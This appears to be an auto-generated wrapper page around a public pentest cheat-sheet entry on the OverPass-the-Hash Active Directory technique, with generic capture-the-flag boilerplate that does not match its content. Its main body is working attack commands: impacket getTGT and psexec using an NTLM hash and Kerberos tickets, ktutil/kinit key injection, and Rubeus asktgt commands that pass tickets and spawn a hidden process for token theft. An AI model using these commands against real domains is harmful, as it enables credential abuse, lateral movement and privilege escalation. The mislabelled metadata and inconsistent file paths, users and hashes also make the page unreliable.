# Hash - OverPass-the-Hash

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-48E59CA270AAD6F6`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/hash-over-pass-the-hash.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/hash-over-pass-the-hash.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Hash - OverPass-the-Hash.

## Concept

Public write-up for Hash - OverPass-the-Hash.

## Objective

Reproduce the documented solution for Hash - OverPass-the-Hash and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Using impacket
- Using Rubeus

## Tools

python, impacket

## Phases

### analysis: Using impacket

Perform the documented Using impacket step.

```bash
root@kali:~$ python ./getTGT.py -hashes ":1a59bd44fe5bec39c44c8cd3524dee" lab.ropnop.com
root@kali:~$ export KRB5CCNAME="/root/impacket-examples/velociraptor.ccache"
root@kali:~$ python3 psexec.py "jurassic.park/velociraptor@labwws02.jurassic.park" -k -no-pass

root@kali:~$ ktutil -k ~/mykeys add -p tgwynn@LAB.ROPNOP.COM -e arcfour-hma-md5 -w 1a59bd44fe5bec39c44c8cd3524dee --hex -V 5
root@kali:~$ kinit -t ~/mykers tgwynn@LAB.ROPNOP.COM
root@kali:~$ klist
```

### analysis: Using Rubeus

Perform the documented Using Rubeus step.

```bash
# Request a TGT as the target user and pass it into the current session
# NOTE: Make sure to clear tickets in the current session (with 'klist purge') to ensure you don't have multiple active TGTs
.\Rubeus.exe asktgt /user:Administrator /rc4:[NTLMHASH] /ptt

# Pass the ticket to a sacrificial hidden process, allowing you to e.g. steal the token from this process (requires elevation)
.\Rubeus.exe asktgt /user:Administrator /rc4:[NTLMHASH] /createnetonly:C:\Windows\System32\cmd.exe
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/hash-over-pass-the-hash.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/hash-over-pass-the-hash.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
